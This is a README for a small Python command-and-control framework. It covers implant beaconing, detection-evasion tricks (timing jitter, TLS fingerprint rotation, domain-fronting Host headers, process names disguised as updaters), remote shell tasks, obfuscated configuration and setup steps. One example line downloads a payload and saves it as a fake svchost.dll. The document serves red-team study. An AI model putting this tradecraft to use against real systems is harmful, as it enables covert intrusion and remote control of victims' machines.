# C2-Playroom — A Lightweight Post-Exploitation experimental project


> ⛔ **DISCLAIMER: This project is for educational and legitimate purposes only** ⛔
>
> You are solely responsible for how you use this code. Do not under any circumstances deploy it against systems you do not own or lack explicit written authorization to test.
>  The author accepts no liability for unauthorized use of this software—including but not limited to violations of local, state, federal, or international law.
---

A minimal, Python-based command-and-control (C2) framework written to practice some core offensive tradecraft: beaconing, encrypted channels, TLS fingerprint evasion, domain fronting, and process masquerading.

This is my first open-source project — a "clean" implementation of the patterns I studied in other similar tools.


## Overview

A four-component C2 architecture built for practical red team operations:

| Component | File | Role |
|-----------|------|------|
| Agent | `agent/beacon.py` | On Target — Periodic beacon, Command dispatch, Result reporting |
| Server | `server/base.py` | Flask API — Task queueing, Result ingestion, Operator interface |
| Store | `server/store.py` | JSON-backed persistence — sessions, task queues, results |
| Protocol | `shared/protocol.py` | Fernet-based symmetric encryption used across all channels |

<img width="855" height="285" alt="chart_1" src="https://github.com/user-attachments/assets/3bcb17cb-b938-4e96-b08a-949856e78b66" />


### Agent Architecture (`agent/beacon.py`)

#### Beaconing — The Core Loop

The agent runs a persistent, periodic check-in loop. On every cycle it:

- 1 -> **Encrypts its unique session ID** and host metadata, and POSTs it to the beacon endpoint.
- 2 -> **Decrypts the server's response** — if a task is queued, dispatches it for execution.
- 3 -> **Computes the next sleep interval** using layered timing obfuscation (details below).

Each run generates a fresh UUID — no two beacons share an identifier, making session correlation harder from threat intel feeds.

---

### Evasion Stack

#### 1. Beacon Delay Obfuscation

Default beacon intervals simulate human-like irregularity rather than the rigid machine pattern defenders expect. Four layers stack on top of each other:

| Layer | Technique | Effect |
|-------|-----------|--------|
| Time-of-day baselines | Different sleep ranges per clock window | Shifts between 30 s and 480 s depending on the hour |
| Uniform jitter | Random offset within the chosen baseline | Breaks any fixed-interval signature |
| Pareto spikes (15% chance) | Heavy-tail power-law draw | Occasionally produces very long gaps that emulate human behaviour |
| Silent bursts (3% chance) | Extended sleep period (2×–8× baseline high) | Mimics the "off" periods between bursts of activity |

Clamped to 5 – 7,200 seconds. Realistic enough to slip past simple IOC dashboards.

#### 2. TLS Client Rotation

Every outbound request uses `tls_client` — a Python wrapper around curl-impersonate (patched curl with BoringSSL) that lets you pick which browser's TLS signature to present. On each request a different profile is selected:

| Fingerprint | Pretends To Be |
|-------------|----------------|
| chrome_112 | Chrome 112 |
| firefox_108 | Firefox 108 |
| safari_16_0 | Safari 16.0 |
| chrome_110 | Chrome 110 |
| edge_111 | Edge 111 |

Profiles are randomized per request (and can repeat). When the channel runs over HTTPS, this shapes the JA3/JARM fingerprint seen by DLP appliances, proxy firewalls, and ZTNA gateways. Over the default plain-HTTP configuration there is no TLS to fingerprint — see [Limitations](#limitations-honest-assessment).

#### 3. Host Header Spoofing

All outbound requests inject a randomized `Host` header pointing to well-known CDNs and SaaS platforms:

```
cdn.discordapp.com, s3.amazonaws.com, cloudfront.net,
firebase.googleapis.com, slack.com, fonts.googleapis.com
```

Over HTTPS routed through a CDN, this is the basis of domain fronting: an inspecting appliance sees traffic to Google Fonts or AWS. Over plain HTTP the header is visible to the receiving server and changes nothing an off-path observer sees — see [Limitations](#limitations-honest-assessment).

#### 4. Process Masquerading

At startup the agent randomly selects a name from a predefined list and applies platform-specific overwriting:

| Platform | Technique |
|----------|-----------|
| Linux | `prctl(PR_SET_NAME)` via libc → changes the `/proc` entry |
| Windows | `SetConsoleTitleW()` → visible in Task Manager / Process Explorer |
| macOS | `argv[0]` only — no `prctl` equivalent exists |
| All | Overwrites `sys.argv[0]` → process listings show the fake name |

Masquerade names are deliberately mundane: `python_updater.exe`, `chrome_update_helper`, `office_sync_service`, `adobe_updater`, `sys_monitor`, `net_daemon`. The goal is to blend into a sysadmin's morning review pass without triggering a suspicious-name alert.

---

### Limitations (honest assessment)

This is a study project, and several techniques above are illustrative rather than operationally effective in the default configuration:

- **The evasion stack is inert over plain HTTP.** The default config talks `http://` to a raw `IP:port`, so there is no TLS to fingerprint — the `tls_client` rotation only randomizes the User-Agent, and the spoofed `Host` header changes nothing an off-path observer can see. Real domain fronting requires HTTPS with SNI routed through a CDN; that is out of scope here.
- **The traffic pattern remains distinctive.** Periodic POSTs with a fixed `{"data": "<base64>"}` body shape, aimed at a non-standard port on a bare IP, are more revealing than any fingerprint. The timing jitter is the one layer that does real work against naive periodicity detection.
- **Masquerading is cosmetic.** `prctl` / console-title renaming affects what a casual `ps` or taskbar shows, not deep host telemetry. On macOS only `argv[0]` is available.
- **The operator store is unencrypted.** `data/store.json` concentrates target metadata (hostname, user, platform, pid) in plain text on the operator machine — losing that box loses the map of every host.

These gaps are documented on purpose: understanding *why* a technique does not apply in a given configuration is half the tradecraft.

---

### Task Dispatcher

The agent dispatches three command types via dictionary-based routing — clean, extensible, and easy to add new task types to:

| Task | Description | Handler |
|------|-------------|---------|
| shell | Remote shell execution on the target | `_execute_shell()` |
| download | Binary / file fetch & save to disk | `download_file()` |
| sleep | Dynamic beacon interval adjustment | `_update_sleep()` (C2-driven) |

Shell commands run via `subprocess.check_output()` with a 60-second timeout, stderr merged into stdout — every return path triggers result reporting back to the server.

### File Download Module

Fetches remote files using streaming downloads in 8 KB chunks:

```python
download_file("http://example.com/payload.exe", "C:\\Windows\\Temp\\svchost.dll")
```

Uses the same randomized client profile as the beacon, and validates the HTTP status before writing (`raise_for_status()`) — error pages are never saved as files.

---

## Agent → Server Communication Flow

```
      Operator                C2 Server (Flask)                Implant
         │                          │                              │
         │ GET  /api/sessions       │                              │
         │ GET  /api/results        │                              │
         │ POST /api/push           │                              │
         ├─────────────────────────►│                              │
         │      plain JSON          │                              │
         │                          │◄──────── POST /api/status ───┤
         │                          │        encrypted beacon      │
         │                          │──────── encrypted task ─────►│
         │                          │                              │ executes
         │                          │◄──────── POST /api/upload ───┤
         │                          │         result output        │
         │                          │─────────── ack "received" ──►│
         │                          │                              │
         │                          ▼                              │
         │                 ┌─────────────────────┐                 │
         │                 │  data/store.json    │                 │
         │                 │  sessions · queues  │                 │
         │                 │  results (atomic)   │                 │
         │                 └─────────────────────┘                 │
```

All agent↔server traffic is wrapped in Fernet ciphertext; operator↔server traffic is plain JSON (see [Server API](#server-api)).

---

## Server API

### Agent-facing (encrypted with Fernet)

| Route | Method | Purpose |
|-------|--------|---------|
| `/api/status` | POST | Agent check-in. Registers/refreshes the session and returns the next queued task. |
| `/api/upload` | POST | Agent submits task execution results. |

### Operator-facing (plain JSON)

| Route | Method | Purpose |
|-------|--------|---------|
| `/api/sessions` | GET | List all known agent sessions (host metadata, timestamps, beacon count, pending tasks). |
| `/api/push` | POST | Queue a task for a known agent. Bare string commands are auto-wrapped as `shell` tasks. |
| `/api/results` | GET | Retrieve stored execution results. `?id=<agent>` filters, `?limit=N` caps per agent (default 20). |

Task types understood by the agent: `shell` (`command`), `download` (`url`, `save_as`), `sleep` (`min`, `max` — adjusts the beacon window).

Queued tasks persist per-agent (`store.task_queue`) until the next beacon round, at which point they are popped (FIFO) and returned to the implant.

---

## Persistence

All server state lives in a single JSON file at `data/store.json` (override with the `C2_STORE_PATH` environment variable):

- **Sessions** — per-agent registry: first/last seen, beacon count, host metadata.
- **Task queues** — pending tasks per agent, so nothing is lost across restarts.
- **Results** — execution output history per agent, capped at 200 entries (oldest trimmed).

Writes are atomic (temp file + rename), so a crash mid-write cannot corrupt the store. A corrupt store file is detected on load and the server starts empty rather than crashing.

---

## Encryption Protocol (`shared/protocol.py`)

Fernet symmetric encryption (AES-128-CBC with HMAC-SHA256) for all in-transit data. A shared key, generated once via `Fernet.generate_key()`, is baked into both agent and server.

```python
encrypt_data("payload!")  →  "gAAAAABh..."   # Fernet token (URL-safe base64 str)
decrypt_data("gAAAAABh...")  →  "payload!"  # str
```

Every HTTP exchange wraps the Fernet token in a JSON payload: `{"data": "..."}`. This means an analyst capturing traffic must first strip the HTTP framing before decrypting — adding a small but meaningful layer of friction against low-effort packet introspection.

---

## Configuration

Server URL, beacon path, and upload endpoint are stored as base64-encoded strings in the source:

```python
_OBF_SERVER_URL = b"eHR0cDovL1lPVVIuU0VSVkVSLklQOjUwMDA="
_OBF_BEACON_EP  = b"YXBpL3N0YXR1cw=="
_OBF_UPLOAD_EP  = b"YXBpL3VwbG9hZA=="
```

Decoded at runtime by `_init_config()`. No plaintext URLs in the static source — this thwarts simple grep-and-dump static analysis and keeps leaked source trees from immediately exposing C2 infrastructure. (Base64 is obfuscation, not encryption — anyone holding the file can decode it in one line.)

Update the URLs with:

```python
base64.b64encode(b"http://YOUR.SERVER.IP:5000")
```

---

## Project Structure

```
C2/
├── agent/
│   └── beacon.py        # Implant — beacon loop, task dispatch, masquerade
├── server/
│   ├── base.py          # C2 Flask API — task queue, results, sessions
│   └── store.py         # JSON-backed persistence (atomic writes)
├── shared/
│   └── protocol.py      # Fernet-based symmetric encryption
├── tests/
│   └── test_c2.py       # End-to-end suite (crypto, flow, persistence)
├── data/                # Runtime state — store.json (gitignored)
├── requirements.txt
├── .gitignore
└── README.md
```

Requires Python 3.8+ (developed and tested on 3.9).

---

## Getting Started

```bash
python -m venv .venv && source .venv/bin/activate
pip install -r requirements.txt
```

1. Generate a Fernet key and replace `_SECRET_KEY` in `shared/protocol.py`:
   ```bash
   python -c "from cryptography.fernet import Fernet; print(Fernet.generate_key().decode())"
   ```
2. Replace the placeholder server URL in `agent/beacon.py` (`_OBF_SERVER_URL`).
3. Start the server: `python server/base.py` — listens on `0.0.0.0:5000`.
4. Run the agent: `python agent/beacon.py`.
5. Operate: `GET /api/sessions` to see agents, `POST /api/push` to queue tasks, `GET /api/results` to read output.

### Requirements

| Dependency | Purpose |
|------------|---------|
| tls-client | Client profile rotation per connection |
| cryptography | Fernet encryption for all payloads |
| flask | C2 server |

---

## Design Decisions

**Why a minimal framework?** Real-world implant engineering is about understanding the primitives, not wrapping abstractions. This project is a clean-room implementation of core patterns — nothing hidden behind a big library — so you learn exactly what each component does and how it fits together.

Key choices:

- **Fernet over custom crypto** — Battle-tested, single-call encryption that handles key rotation safely. No reinvention here; red team tooling should focus on C2 logic, not primitive math.
- **Dictionary-dispatched task routing** — Add a new handler to `_TASK_HANDLERS` and you're done. Clean separation vs if/elif sprawl.
- **Base64-obfuscated config at rest** — Zero plaintext URLs in the source. Grep won't save an analyst who just dumps your source tree. (Obfuscation, not secrecy — see [Configuration](#configuration).)
- **Layered timing instead of a single delay** — One pattern = detection. Stacked patterns (time-of-day + jitter + Pareto heavy-tail + silent bursts) are much harder to fingerprint without long observation windows.
- **Atomic persistence** — A C2 server that loses its task queue on restart is a C2 server you can't trust mid-operation. Temp-file + rename writes, corrupt-file recovery.

---

## Tests

```bash
python -m unittest discover -s tests -v
```

Covers the crypto round-trip, the full beacon → push → deliver → result flow, persistence across restarts, and the agent's timing/masquerade logic.

---

## Author

Built for learning and practical engagement. This is my first open-source project — a foundation I'm continuing to iterate on as my offensive security skills develop.
